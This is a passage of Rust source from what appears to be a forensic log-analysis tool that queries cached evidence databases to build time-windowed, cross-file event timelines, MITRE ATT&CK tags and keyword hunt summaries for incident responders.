    add_col(&resolved.user_col);
    add_col(&resolved.host_col);
    add_col(&resolved.ip_col);
    add_col(&resolved.action_col);
    add_col(&resolved.method_col);
    add_col(&resolved.status_col);
    add_col(&resolved.substatus_col);
    add_col(&resolved.uri_col);
    add_col(&resolved.query_col);
    add_col(&resolved.bytes_col);
    add_col(&resolved.user_agent_col);
    add_col(&resolved.referer_col);
    add_col(&resolved.detail_col);

    // Include all evidence columns so the Unified Grid can display full file columns
    for c in columns {
        if !selected_cols.contains(&c.sql_name) {
            selected_cols.push(c.sql_name.clone());
        }
    }

    let mut select_sql = String::new();
    for c in &selected_cols {
        if columns.iter().any(|meta| meta.sql_name == *c && meta.inferred_type == "blob") {
            select_sql.push_str(&format!(", r.{}", db::quote_ident(c)));
        } else {
            select_sql.push_str(&format!(", CAST(r.{} AS TEXT)", db::quote_ident(c)));
        }
    }

    let has_source_locations = table_exists(conn, "_source_record_locations").unwrap_or(false);
    if has_source_locations {
        select_sql.push_str(", (SELECT record_num FROM _source_record_locations WHERE row_num=r.row_num), (SELECT line_num FROM _source_record_locations WHERE row_num=r.row_num), (SELECT byte_offset FROM _source_record_locations WHERE row_num=r.row_num)");
    }
    let limit_clause = if let Some(cap) = max_events {
        // When filtering across multiple/unnormalized timestamp columns, scan rows before capping.
        if use_single_row_time_sql || !has_window {
            format!(" LIMIT {cap}")
        } else {
            String::new()
        }
    } else {
        String::new()
    };

    let query = if use_single_row_time_sql && has_window {
        format!(
            "SELECT r.row_num, rt.epoch_ms, rt.utc_text {select_sql}
             FROM _timeline_temp t
             JOIN rows r ON r.row_num = t.row_num
             JOIN _row_time rt ON rt.row_num = r.row_num
             WHERE (?1 IS NULL OR rt.epoch_ms >= ?1)
               AND (?2 IS NULL OR rt.epoch_ms <= ?2)
             ORDER BY rt.epoch_ms ASC, r.row_num ASC{limit_clause}"
        )
    } else if has_time {
        format!(
            "SELECT r.row_num, rt.epoch_ms, rt.utc_text {select_sql}
             FROM _timeline_temp t
             JOIN rows r ON r.row_num = t.row_num
             LEFT JOIN _row_time rt ON rt.row_num = r.row_num
             ORDER BY COALESCE(rt.epoch_ms, 9223372036854775807) ASC, r.row_num ASC{limit_clause}"
        )
    } else {
        format!(
            "SELECT r.row_num, NULL, NULL {select_sql}
             FROM _timeline_temp t
             JOIN rows r ON r.row_num = t.row_num
             ORDER BY r.row_num ASC{limit_clause}"
        )
    };

    let mut intel_map: HashMap<i64, Vec<String>> = HashMap::new();
    if table_exists(conn, "_intel_match").unwrap_or(false) {
        let intel_query = "SELECT m.row_num, m.technique_id, m.technique_name, COALESCE(m.tactic_name, '')
             FROM _intel_match m
             JOIN _timeline_temp t ON t.row_num = m.row_num
             ORDER BY m.score DESC";
        let mut stmt = conn.prepare(intel_query);
        if let Ok(ref mut s) = stmt {
            if let Ok(rows) = s.query_map([], |r| {
                Ok((
                    r.get::<_, i64>(0)?,
                    r.get::<_, String>(1)?,
                    r.get::<_, String>(2)?,
                    r.get::<_, String>(3)?,
                ))
            }) {
                for item in rows.flatten() {
                    let entry = intel_map.entry(item.0).or_default();
                    if entry.len() < 3 {
                        if !item.3.is_empty() {
                            entry.push(format!("{} {} [{}]", item.1, item.2, item.3));
                        } else {
                            entry.push(format!("{} {}", item.1, item.2));
                        }
                    }
                }
            }
        }
    }

    let mut col_idx_map: HashMap<String, usize> = HashMap::new();
    for (idx, c) in selected_cols.iter().enumerate() {
        col_idx_map.insert(c.clone(), 3 + idx);
    }

    let mut events = Vec::new();
    let mut fallback_matched_count: usize = 0;

    if let Ok(mut stmt) = conn.prepare(&query) {
        let mut rows_iter = if use_single_row_time_sql && has_window {
            stmt.query(rusqlite::params![from_epoch_ms, to_epoch_ms])
        } else {
            stmt.query([])
        };

        if let Ok(ref mut rows) = rows_iter {
            while let Ok(Some(r)) = rows.next() {
                let row_num: i64 = match r.get(0) {
                    Ok(v) => v,
                    Err(_) => continue,
                };
                let epoch_ms: Option<i64> = r.get(1).ok().flatten();
                let utc_text: Option<String> = r.get(2).ok().flatten();

                let get_col = |col_opt: &Option<String>| -> Option<String> {
                    col_opt.as_ref().and_then(|c| {
                        col_idx_map.get(c).and_then(|&idx| r.get::<_, Option<String>>(idx).ok().flatten())
                    })
                };

                let raw_time = get_col(&resolved.raw_time_col);
                let mut final_epoch = epoch_ms;
                let mut final_utc = utc_text;
                if final_epoch.is_none() && raw_time.is_some() {
                    let (fe, fu) = time::parse_flexible_timestamp(raw_time.as_ref().unwrap(), true);
                    if fe.is_some() {
                        final_epoch = fe;
                    }
                    if fu.is_some() {
                        final_utc = fu;
                    }
                }

                // Filter BEFORE allocating raw_fields or parsing raw_evidence JSON.
                // When multiple timestamp columns exist (e.g. MFT MACB), match if ANY timestamp column
                // falls within [from_epoch_ms, to_epoch_ms] and promote that timestamp for display/sorting.
                if !use_single_row_time_sql && has_window {
                    let mut matched_any = epoch_matches_window(final_epoch, from_epoch_ms, to_epoch_ms);
                    if !matched_any {
                        for ts_col in &multi_ts_cols {
                            if let Some(&idx) = col_idx_map.get(ts_col) {
                                if let Ok(Some(val)) = r.get::<_, Option<String>>(idx) {
                                    let trimmed = val.trim();
                                    if trimmed.is_empty() {
                                        continue;
                                    }
                                    let (fe, fu) = time::parse_flexible_timestamp(trimmed, true);
                                    if epoch_matches_window(fe, from_epoch_ms, to_epoch_ms) {
                                        final_epoch = fe;
                                        if fu.is_some() {
                                            final_utc = fu;
                                        }
                                        matched_any = true;
                                        break;
                                    }
                                }
                            }
                        }
                    }
                    if !matched_any {
                        continue;
                    }
                }

                fallback_matched_count += 1;
                if let Some(cap) = max_events {
                    if events.len() >= cap {
                        continue;
                    }
                }

                let user = get_col(&resolved.user_col);
                let host_raw = get_col(&resolved.host_col);
                let ip_raw = get_col(&resolved.ip_col);
                let action_raw = get_col(&resolved.action_col);
                let method = get_col(&resolved.method_col);
                let status = get_col(&resolved.status_col);
                let substatus = get_col(&resolved.substatus_col);
                let uri = get_col(&resolved.uri_col);
                let query_param = get_col(&resolved.query_col);
                let bytes = get_col(&resolved.bytes_col);
                let user_agent = get_col(&resolved.user_agent_col);
                let referer = get_col(&resolved.referer_col);
                let detail = get_col(&resolved.detail_col);

                let host = format_combined_host_ip(host_raw.as_deref(), ip_raw.as_deref());

                // Normalize action for HTTP / API / web requests (e.g., "POST /uploads/shell.php")
                let action = match (method.as_deref(), uri.as_deref(), action_raw.as_deref()) {
                    (Some(m), Some(u), Some(a))
                        if a.eq_ignore_ascii_case(m) || a == u || a == "event recorded" =>
                    {
                        Some(format!("{m} {u}"))
                    }
                    (Some(m), Some(u), None) => Some(format!("{m} {u}")),
                    _ => action_raw,
                };

                let details = synthesize_event_details(
                    status.as_deref(),
                    method.as_deref(),
                    uri.as_deref(),
                    query_param.as_deref(),
                    bytes.as_deref(),
                    user_agent.as_deref(),
                    referer.as_deref(),
                    substatus.as_deref(),
                    detail.as_deref(),
                );

                let mut raw_fields: HashMap<String, String> = HashMap::new();
                for c in columns {
                    if let Some(&idx) = col_idx_map.get(&c.sql_name) {
                        if let Ok(Some(val)) = r.get::<_, Option<String>>(idx) {
                            let trimmed = val.trim();
                            if !trimmed.is_empty() {
                                raw_fields.insert(c.original_name.clone(), trimmed.to_string());
                            }
                        }
                    }
                }

                if has_source_locations {
                    let idx = 3 + selected_cols.len();
                    for (i,key) in ["source_record_num","source_line_num","byte_offset"].iter().enumerate() {
                        if let Ok(Some(value)) = r.get::<_,Option<i64>>(idx+i) {
                            raw_fields.insert((*key).to_string(),value.to_string());
                        }
                    }
                    raw_fields.insert("source_locator_kind".into(),"csv_parser_record_1_based_including_header; decoded_stream_boundary".into());
                }
                if let Some(raw_ev) = raw_fields.get("raw_evidence").cloned() {
                    if let Ok(serde_json::Value::Object(map)) = serde_json::from_str::<serde_json::Value>(&raw_ev) {
                        for (k, v) in map {
                            if !raw_fields.contains_key(&k) {
                                let s = match v {
                                    serde_json::Value::String(st) => st,
                                    other => other.to_string(),
                                };
                                let trimmed = s.trim();
                                if !trimmed.is_empty() {
                                    raw_fields.insert(k, trimmed.to_string());
                                }
                            }
                        }
                    }
                }

                let tags = intel_map.get(&row_num).cloned().unwrap_or_default();
                let platform = raw_fields
                    .get("norm_platform")
                    .or_else(|| raw_fields.get("platform"))
                    .cloned();
                let log_source = raw_fields
                    .get("norm_log_source")
                    .or_else(|| raw_fields.get("log_source"))
                    .cloned();
                events.push(CorrelatedTimelineEvent {
                    row_num,
                    file_name: file_name.to_string(),
                    path: file_path.to_string(),
                    epoch_ms: final_epoch,
                    utc_text: final_utc,
                    user,
                    host,
                    action,
                    details,
                    mitre_tags: tags,
                    raw_fields,
                    platform,
                    log_source,
                });
            }
        }
    }

    events.sort_by(|a, b| {
        match (a.epoch_ms, b.epoch_ms) {
            (Some(ea), Some(eb)) => ea.cmp(&eb).then_with(|| a.row_num.cmp(&b.row_num)),
            (Some(_), None) => std::cmp::Ordering::Less,
            (None, Some(_)) => std::cmp::Ordering::Greater,
            (None, None) => a.row_num.cmp(&b.row_num),
        }
    });

    let total_matched = sql_total_matched.unwrap_or(fallback_matched_count).max(events.len());
    (events, total_matched)
}

pub fn collect_events_across_files(
    targets: &[FileTarget],
    keywords: &[String],
) -> (Vec<CorrelatedTimelineEvent>, usize) {
    let batch = collect_events_across_files_windowed(targets, keywords, None, None, None);
    (batch.events, batch.scanned_files)
}

pub fn collect_events_across_files_windowed(
    targets: &[FileTarget],
    keywords: &[String],
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
    max_events: Option<usize>,
) -> WindowedTimelineBatch {
    collect_events_across_files_windowed_with_options(
        targets,
        keywords,
        from_epoch_ms,
        to_epoch_ms,
        max_events,
        &TimelineFilterOptions::default(),
    )
}

pub fn collect_events_across_files_windowed_with_options(
    targets: &[FileTarget],
    keywords: &[String],
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
    max_events: Option<usize>,
    opts: &TimelineFilterOptions,
) -> WindowedTimelineBatch {
    let mut all_events: Vec<CorrelatedTimelineEvent> = Vec::new();
    let mut total_matched: usize = 0;
    let mut scanned_count = 0;
    let mut hidden_noise_count: usize = 0;

    for target in targets {
        let file_name = std::path::Path::new(&target.path)
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_else(|| target.path.clone());
        let (_sheet_name, db_path) = match target.ensure_cached_db() {
            Ok(pair) => pair,
            Err(_) => continue,
        };

        if !db_path.exists() {
            continue;
        }

        let mut conn = match db::open(&db_path) {
            Ok(c) => c,
            Err(_) => continue,
        };

        let columns = match db::load_columns(&conn) {
            Ok(cols) => cols,
            Err(_) => continue,
        };

        // If _row_time table doesn't exist or has no rows, try quick timestamp normalization
        if !row_time_available(&conn).unwrap_or(false) {
            let _ = time::normalize_timestamp_column_auto_fallback(&mut conn, &columns, Some("UTC"), Some("month_first"));
        }

        if opts.hide_benign_noise {
            hidden_noise_count += count_hidden_noise_rows(&conn, &columns, from_epoch_ms, to_epoch_ms);
        }

        let (row_ids, precomputed_total) = match find_matching_timeline_rows_bounded_with_options(
            &conn,
            keywords,
            &columns,
            from_epoch_ms,
            to_epoch_ms,
            max_events,
            opts,
        ) {
            Ok(res) => res,
            Err(_) => continue,
        };

        if row_ids.is_empty() && precomputed_total.unwrap_or(0) == 0 {
            continue;
        }

        scanned_count += 1;

        // Once we already hold `cap` timestamped events, only extract events whose timestamp is
        // <= the current `cap`-th earliest timestamp, while preserving exact `file_total`.
        let cutoff_extract_to = if precomputed_total.is_some() {
            if let Some(cap) = max_events {
                if all_events.len() >= cap && all_events.iter().all(|e| e.epoch_ms.is_some()) {
                    all_events.last().and_then(|e| e.epoch_ms).map(|cutoff| {
                        to_epoch_ms.map_or(cutoff, |t| t.min(cutoff))
                    })
                } else {
                    to_epoch_ms
                }
            } else {
                to_epoch_ms
            }
        } else {
            to_epoch_ms
        };

        let (events, extracted_total) = extract_correlated_events_for_rows_windowed_with_options(
            &conn,
            &columns,
            &row_ids,
            &file_name,
            &target.path,
            from_epoch_ms,
            cutoff_extract_to,
            max_events,
            opts,
        );
        let file_total = precomputed_total.unwrap_or(extracted_total).max(events.len());
        total_matched += file_total;
        all_events.extend(events);

        // Keep chronological order and bounded memory across files after each file merge.
        all_events.sort_by(|a, b| {
            match (a.epoch_ms, b.epoch_ms) {
                (Some(ea), Some(eb)) => ea.cmp(&eb),
                (Some(_), None) => std::cmp::Ordering::Less,
                (None, Some(_)) => std::cmp::Ordering::Greater,
                (None, None) => a.file_name.cmp(&b.file_name).then(a.row_num.cmp(&b.row_num)),
            }
        });
        if let Some(cap) = max_events {
            if all_events.len() > cap {
                all_events.truncate(cap);
            }
        }
    }

    let effective_cap = max_events.unwrap_or(total_matched);
    let truncated = max_events.map_or(false, |cap| total_matched > cap || all_events.len() < total_matched);

    WindowedTimelineBatch {
        events: all_events,
        total_matched,
        truncated,
        max_events: effective_cap,
        scanned_files: scanned_count,
        hidden_noise_count,
    }
}

/// Computes the true earliest and latest timestamps across all loaded files from SQLite without
/// loading full rows into memory (uses `_row_time` index or `MIN`/`MAX` on timestamp columns).
pub fn compute_case_time_bounds(targets: &[FileTarget]) -> CaseTimeBounds {
    let mut min_epoch: Option<i64> = None;
    let mut max_epoch: Option<i64> = None;
    let mut files_with_timestamps = 0usize;

    let mut consider = |ep: Option<i64>| {
        if let Some(val) = ep.filter(|v| *v > 0) {
            min_epoch = Some(min_epoch.map_or(val, |m| m.min(val)));
            max_epoch = Some(max_epoch.map_or(val, |m| m.max(val)));
        }
    };

    for target in targets {
        let (_sheet, db_path) = match target.ensure_cached_db() {
            Ok(pair) => pair,
            Err(_) => continue,
        };
        if !db_path.exists() {
            continue;
        }
        let conn = match db::open(&db_path) {
            Ok(c) => c,
            Err(_) => continue,
        };
        let columns = match db::load_columns(&conn) {
            Ok(cols) => cols,
            Err(_) => continue,
        };

        let mut file_has_ts = false;
        if row_time_available(&conn).unwrap_or(false) {
            if let Ok((mn, mx)) = conn.query_row(
                "SELECT MIN(epoch_ms), MAX(epoch_ms) FROM _row_time",
                [],
                |r| Ok((r.get::<_, Option<i64>>(0)?, r.get::<_, Option<i64>>(1)?)),
            ) {
                if mn.is_some() || mx.is_some() {
                    file_has_ts = true;
                    consider(mn);
                    consider(mx);
                }
            }
        }

        let ts_cols = candidate_timestamp_columns(&conn, &columns);
        // Also inspect additional timestamp columns (e.g. MFT MACB LastModified/LastAccess)
        // when _row_time wasn't built or when the file has multiple timestamp columns.
        if !file_has_ts || ts_cols.len() > 1 {
            for col_name in &ts_cols {
                let ident = db::quote_ident(col_name);
                let sql = format!(
                    "SELECT MIN({ident}), MAX({ident}) FROM rows WHERE {ident} IS NOT NULL AND {ident} != ''"
                );
                if let Ok((mn_str, mx_str)) = conn.query_row(&sql, [], |r| {
                    Ok((r.get::<_, Option<String>>(0)?, r.get::<_, Option<String>>(1)?))
                }) {
                    for s_opt in [mn_str, mx_str] {
                        if let Some(s) = s_opt {
                            let (ep, _) = time::parse_flexible_timestamp(s.trim(), true);
                            if ep.is_some() {
                                file_has_ts = true;
                                consider(ep);
                            }
                        }
                    }
                }
            }
        }

        if file_has_ts {
            files_with_timestamps += 1;
        }
    }

    CaseTimeBounds {
        min_epoch_ms: min_epoch,
        max_epoch_ms: max_epoch,
        files_with_timestamps,
    }
}

pub fn extract_unified_events_for_ioc(
    targets: &[FileTarget],
    ioc_value: &str,
) -> Vec<CorrelatedTimelineEvent> {
    let clean = ioc_value.trim();
    if clean.is_empty() {
        return Vec::new();
    }
    let keywords = vec![clean.to_string()];
    let batch = collect_events_across_files_windowed(
        targets,
        &keywords,
        None,
        None,
        Some(MAX_IPC_TIMELINE_EVENTS),
    );
    batch.events
}

pub fn extract_unified_events_for_indicators(
    targets: &[FileTarget],
    indicators: &[String],
) -> Vec<CorrelatedTimelineEvent> {
    extract_unified_events_for_indicators_windowed(
        targets,
        indicators,
        None,
        None,
        Some(MAX_IPC_TIMELINE_EVENTS),
    )
    .events
}

pub fn extract_unified_events_for_indicators_windowed(
    targets: &[FileTarget],
    indicators: &[String],
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
    max_events: Option<usize>,
) -> WindowedTimelineBatch {
    extract_unified_events_for_indicators_windowed_with_options(
        targets,
        indicators,
        from_epoch_ms,
        to_epoch_ms,
        max_events,
        &TimelineFilterOptions::default(),
    )
}

pub fn extract_unified_events_for_indicators_windowed_with_options(
    targets: &[FileTarget],
    indicators: &[String],
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
    max_events: Option<usize>,
    opts: &TimelineFilterOptions,
) -> WindowedTimelineBatch {
    let clean_indicators: Vec<String> = indicators
        .iter()
        .map(|i| i.trim().to_string())
        .filter(|i| !i.is_empty())
        .collect();
    collect_events_across_files_windowed_with_options(
        targets,
        &clean_indicators,
        from_epoch_ms,
        to_epoch_ms,
        max_events,
        opts,
    )
}

pub fn multi_file_timeline(
    targets: &[FileTarget],
    ask_text: &str,
) -> Result<AnalystAnswer> {
    let keywords = extract_timeline_keywords(ask_text);
    let kw_desc = if keywords.is_empty() {
        "all notable events".to_string()
    } else {
        format!("'{}'", keywords.join("', '"))
    };

    let (all_events, scanned_count) = collect_events_across_files(targets, &keywords);

    if all_events.is_empty() {
        return Ok(AnalystAnswer {
            intent: "timeline".to_string(),
            headline: format!("No timeline events found matching {kw_desc} across loaded files."),
            sections: vec![AnalystSection {
                heading: "Keyword Timeline".to_string(),
                lines: vec![AnalystLine {
                    text: format!("No events found matching {kw_desc} across {scanned_count} files."),
                    rows: Vec::new(),
                }],
            }],
            steps: vec![AnalystStep {
                step: "multi_file_timeline".to_string(),
                status: "ran".to_string(),
                detail: format!("scanned {scanned_count} files, 0 matches"),
            }],
            report_requested: false,
            use_guided_search: false,
            scan: None,
            anomalies: None,
            activity: None,
            correlated_events: Some(Vec::new()),
        });
    }

    let mut first_epoch: Option<i64> = None;
    let mut last_epoch: Option<i64> = None;
    let mut prev_epoch: Option<i64> = None;

    for row in &all_events {
        if let Some(ep) = row.epoch_ms {
            if first_epoch.is_none() {
                first_epoch = Some(ep);
            }
            last_epoch = Some(ep);
        }
    }

    let duration_str = match (first_epoch, last_epoch) {
        (Some(start), Some(end)) if end >= start => format_duration_ms(end - start),
        _ => String::new(),
    };

    let span_summary = if !duration_str.is_empty() {
        format!(" (spanning {duration_str})")
    } else {
        String::new()
    };

    let total_count = all_events.len();
    let file_label = if scanned_count > 1 {
        format!("across {scanned_count} files: ")
    } else {
        String::new()
    };

    let mut file_events: HashMap<String, Vec<i64>> = HashMap::new();
    for row in &all_events {
        file_events.entry(row.file_name.clone()).or_default().push(row.row_num);
    }

    let (file_tag, first_line_rows) = if file_events.len() == 1 {
        let (fname, f_rows) = file_events.iter().next().unwrap();
        (format!(" [{fname}]"), f_rows.clone())
    } else {
        (String::new(), Vec::new())
    };

    let mut lines = Vec::new();
    lines.push(AnalystLine {
        text: format!(
            "Chronological sequence {file_label}{total_count} matching events identified for {kw_desc}{span_summary}.{file_tag}"
        ),
        rows: first_line_rows,
    });

    if file_events.len() > 1 {
        for (fname, f_rows) in &file_events {
            lines.push(AnalystLine {
                text: format!("[{fname}] {} correlated event(s) across timeline.", f_rows.len()),
                rows: f_rows.clone(),
            });
        }
    }

    for row in all_events.iter().take(MAX_NARRATED_TIMELINE_EVENTS) {
        let delta_str = match (row.epoch_ms, prev_epoch) {
            (Some(curr), Some(prev)) if curr >= prev => {
                format!("+{}", format_duration_ms(curr - prev))
            }
            (Some(_), None) => "+0s".to_string(),
            _ => String::new(),
        };
        if let Some(ep) = row.epoch_ms {
            prev_epoch = Some(ep);
        }

        let time_part = if let Some(ref utc) = row.utc_text {
            let d_tag = if !delta_str.is_empty() {
                format!(" ({delta_str})")
            } else {
                String::new()
            };
            format!("{utc}{d_tag}")
        } else {
            format!("Row #{}", row.row_num)
        };

        let mut details = Vec::new();
        if let Some(ref u) = row.user {
            if !u.trim().is_empty() {
                details.push(format!("user {u}"));
            }
        }
        if let Some(ref h) = row.host {
            if !h.trim().is_empty() {
                details.push(format!("on host {h}"));
            }
        }
        let actor_host_str = if details.is_empty() {
            String::new()
        } else {
            format!("{}: ", details.join(" "))
        };

        let action_str = row.action.as_deref().unwrap_or("").trim();
        let action_display = if action_str.len() > 120 {
            format!("{}...", safe_truncate_str(action_str, 117))
        } else if !action_str.is_empty() {
            action_str.to_string()
        } else {
            "event recorded".to_string()
        };

        let mitre_tags = if !row.mitre_tags.is_empty() {
            format!(" [{}]", row.mitre_tags.join(" | "))
        } else {
            String::new()
        };

        lines.push(AnalystLine {
            text: format!("{time_part} [{}] — {actor_host_str}{action_display}{mitre_tags}", row.file_name),
            rows: vec![row.row_num],
        });
    }

    if total_count > MAX_NARRATED_TIMELINE_EVENTS {
        lines.push(AnalystLine {
            text: format!(
                "… and {} more events in sequence across {scanned_count} files.",
                total_count - MAX_NARRATED_TIMELINE_EVENTS
            ),
            rows: Vec::new(),
        });
    }

    let headline = format!(
        "Chronological timeline across {scanned_count} files: {total_count} events identified for {kw_desc}{span_summary}."
    );

    Ok(AnalystAnswer {
        intent: "timeline".to_string(),
        headline,
        sections: vec![AnalystSection {
            heading: "Keyword Timeline".to_string(),
            lines,
        }],
        steps: vec![AnalystStep {
            step: "multi_file_timeline".to_string(),
            status: "ran".to_string(),
            detail: format!("merged timeline from {scanned_count} files"),
        }],
        report_requested: false,
        use_guided_search: false,
        scan: None,
        anomalies: None,
        activity: None,
        correlated_events: Some(all_events),
    })
}

pub fn multi_file_hunt(
    targets: &[FileTarget],
    ask_text: &str,
) -> Result<AnalystAnswer> {
    let (topic_name, patterns) = resolve_hunt_patterns(ask_text);

    let mut all_events: Vec<CorrelatedTimelineEvent> = Vec::new();
    let mut file_all_names: Vec<String> = Vec::new();
    let mut file_match_counts: HashMap<String, usize> = HashMap::new();
    let mut file_row_ids: HashMap<String, Vec<i64>> = HashMap::new();
    let mut file_operations: HashMap<String, HashMap<String, usize>> = HashMap::new();
    let mut file_users: HashMap<String, HashSet<String>> = HashMap::new();
    let mut file_rule_details: HashMap<String, Vec<(String, i64)>> = HashMap::new();
    let mut file_mitre: HashMap<String, Vec<(String, String, i64, Vec<i64>)>> = HashMap::new();
    let mut scanned_count = 0;

    for target in targets {
        let file_name = std::path::Path::new(&target.path)
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_else(|| target.path.clone());
        let sheet_name = target.sheet.clone().unwrap_or_default();
        if !file_all_names.contains(&file_name) {
            file_all_names.push(file_name.clone());
        }

        let db_path = if let Some(ref p) = target.cache_db_path {
            let candidate = std::path::PathBuf::from(p);
            if candidate.exists() {
                candidate
            } else {
                db::cache_db_path(std::path::Path::new(&target.path), &sheet_name)
                    .unwrap_or_else(|_| std::path::PathBuf::from(p))
            }
        } else {
            match db::cache_db_path(std::path::Path::new(&target.path), &sheet_name) {
                Ok(p) => p,
                Err(_) => continue,
            }
        };

        if !db_path.exists() {
            continue;
        }

        let mut conn = match db::open(&db_path) {
            Ok(c) => c,
            Err(_) => continue,
        };

        let columns = match db::load_columns(&conn) {
            Ok(cols) => cols,
            Err(_) => continue,
        };

        if !row_time_available(&conn).unwrap_or(false) {
            let _ = time::normalize_timestamp_column_auto_fallback(&mut conn, &columns, Some("UTC"), Some("month_first"));
        }

        let row_ids = match find_hunt_rows(&conn, &patterns, &columns) {
            Ok(ids) => ids,
            Err(_) => continue,
        };

        scanned_count += 1;

        if row_ids.is_empty() {
            continue;
        }

        file_match_counts.insert(file_name.clone(), row_ids.len());
        file_row_ids.insert(file_name.clone(), row_ids.clone());

        // Extract rule details if present in AuditData or Parameters
        let detail_col = columns.iter().find(|c| {
            let l = c.original_name.to_lowercase();
            l.contains("audit") || l.contains("param") || l.contains("detail") || l.contains("message")
        });
        if let Some(col) = detail_col {
            let ident = db::quote_ident(&col.sql_name);
            let sql = format!(
                "SELECT row_num, {ident} FROM rows WHERE {ident} IS NOT NULL AND TRIM({ident}) != '' LIMIT 60"
            );
            if let Ok(mut stmt) = conn.prepare(&sql) {
                if let Ok(details) = stmt.query_map([], |r| Ok((r.get::<_, i64>(0)?, r.get::<_, String>(1)?))) {
                    for (row_num, text) in details.flatten() {
                        if !row_ids.contains(&row_num) {
                            continue;
                        }
                        let mut extracted = Vec::new();
                        for key in &["ForwardTo", "RedirectTo", "ForwardAsAttachmentTo", "DeliverToMailboxAndForward", "Name", "RuleName", "TargetUser"] {
                            if let Some(pos) = find_ascii_case_insensitive(&text, key) {
                                let slice = &text[pos..];
                                let snippet: String = slice.chars().take(80).collect();
                                extracted.push(snippet);
                            }
                        }
                        if !extracted.is_empty() {
                            let desc = extracted.join("; ");
                            file_rule_details.entry(file_name.clone()).or_default().push((desc, row_num));
                            if file_rule_details.get(&file_name).map(|v| v.len()).unwrap_or(0) >= 3 {
                                break;
                            }
                        }
                    }
                }
            }
        }

        // Extract MITRE matches for this file
        if !table_exists(&conn, "_intel_match").unwrap_or(false) {
            if let Ok(ev_cols) = guided_query::active_evidence_columns(&conn) {
                if !ev_cols.is_empty() {
                    let _ = matcher::scan_connection(&mut conn, &ev_cols, |_, _, _| {});
                }
            }
        }
        if table_exists(&conn, "_intel_match").unwrap_or(false) {
            let sql = "SELECT technique_id, technique_name, COUNT(DISTINCT row_num), GROUP_CONCAT(DISTINCT row_num)
                       FROM _intel_match
                       GROUP BY technique_id, technique_name
                       ORDER BY COUNT(*) DESC LIMIT 5";
            if let Ok(mut stmt) = conn.prepare(sql) {
                if let Ok(techs) = stmt.query_map([], |r| {
                    let tid: String = r.get(0)?;
                    let tname: String = r.get(1)?;
                    let count: i64 = r.get(2)?;
                    let rows_str: String = r.get(3)?;
                    let rnums: Vec<i64> = rows_str
                        .split(',')
                        .filter_map(|s| s.parse::<i64>().ok())
                        .take(20)
                        .collect();
                    Ok((tid, tname, count, rnums))
                }) {
                    let ask_lower = ask_text.to_lowercase();
                    let is_general_security = ask_lower.contains("mitre")
                        || ask_lower.contains("att&ck")
                        || ask_lower.contains("attack")
                        || ask_lower.contains("suspicious")
                        || ask_lower.contains("breach")
                        || ask_lower.contains("threat");
                    for item in techs.flatten() {
                        let matches_patterns = is_general_security || patterns.iter().any(|p| {
                            let pl = p.to_lowercase();
                            item.0.to_lowercase().contains(&pl) || item.1.to_lowercase().contains(&pl)
                        });
                        if matches_patterns {
                            file_mitre.entry(file_name.clone()).or_default().push(item);
                        }
                    }
                }
            }
        }

        let events = extract_correlated_events_for_rows(
            &conn,
            &columns,
            &row_ids,
            &file_name,
            &target.path,
        );
        for ev in events {
            if let Some(ref u) = ev.user {
                if !u.trim().is_empty() {
                    file_users.entry(file_name.clone()).or_default().insert(u.clone());
                }
            }
            if let Some(ref a) = ev.action {
                if !a.trim().is_empty() {
                    *file_operations.entry(file_name.clone()).or_default().entry(a.clone()).or_insert(0) += 1;
                }
            }
            all_events.push(ev);
        }
    }

    if all_events.is_empty() {
        return Ok(AnalystAnswer {
            intent: "hunt".to_string(),
            headline: format!("No events found matching '{topic_name}' across {scanned_count} loaded file(s)."),
            sections: vec![AnalystSection {
                heading: format!("Hunt Findings: {topic_name}"),
                lines: vec![AnalystLine {
                    text: format!("No events matching '{topic_name}' were identified across {scanned_count} loaded file(s)."),
                    rows: Vec::new(),
                }],
            }],
            steps: vec![AnalystStep {
                step: "multi_file_hunt".to_string(),
                status: "ran".to_string(),
                detail: format!("scanned {scanned_count} files, 0 matches"),
            }],
            report_requested: false,
            use_guided_search: false,
            scan: None,
            anomalies: None,
            activity: None,
            correlated_events: Some(Vec::new()),
        });
    }

    // Sort chronologically across files
    all_events.sort_by(|a, b| {
        match (a.epoch_ms, b.epoch_ms) {
            (Some(ea), Some(eb)) => ea.cmp(&eb),
            (Some(_), None) => std::cmp::Ordering::Less,
            (None, Some(_)) => std::cmp::Ordering::Greater,
            (None, None) => a.file_name.cmp(&b.file_name).then(a.row_num.cmp(&b.row_num)),
        }
    });

    let total_events = all_events.len();

    // Build Findings section
    let mut findings_lines = Vec::new();
    let file_summaries: Vec<String> = file_match_counts
        .iter()
        .map(|(fname, count)| format!("{fname} ({count} events)"))
        .collect();
    findings_lines.push(AnalystLine {
        text: format!(
            "Identified {total_events} event(s) matching '{topic_name}' across {} file(s) (scanned {scanned_count} files): {}.",
            file_match_counts.len(),
            file_summaries.join(", ")
        ),
        rows: Vec::new(),
    });

    for fname in &file_all_names {
        if let Some(_count) = file_match_counts.get(fname) {
            let all_file_rows = file_row_ids.get(fname).cloned().unwrap_or_default();
            if let Some(ops) = file_operations.get(fname) {
                let op_descs: Vec<String> = ops.iter().map(|(op, c)| format!("'{op}' ({c})")).collect();
                findings_lines.push(AnalystLine {
                    text: format!("[{fname}] Operations: {}.", op_descs.join(", ")),
                    rows: all_file_rows.clone(),
                });
            }
            if let Some(details) = file_rule_details.get(fname) {
                for (desc, rnum) in details {
                    findings_lines.push(AnalystLine {
                        text: format!("[{fname}] Rule / action detail: {desc}"),
                        rows: vec![*rnum],
                    });
                }
            }
            if let Some(mitre_items) = file_mitre.get(fname) {
                for (tid, tname, count, rnums) in mitre_items {
                    findings_lines.push(AnalystLine {
                        text: format!("[{fname}] MITRE ATT&CK: {tname} ({tid}) — {count} matching row(s)."),
                        rows: rnums.clone(),
                    });
                }
            }
            if let Some(users) = file_users.get(fname) {
                let user_list: Vec<String> = users.iter().cloned().collect();
                findings_lines.push(AnalystLine {
                    text: format!("[{fname}] Involved users: {}.", user_list.join(", ")),
                    rows: Vec::new(),
                });
            }
        } else {
            findings_lines.push(AnalystLine {
                text: format!("[{fname}] 0 matching events found for '{topic_name}'."),
                rows: Vec::new(),
            });
        }
    }

    let findings_sec = AnalystSection {
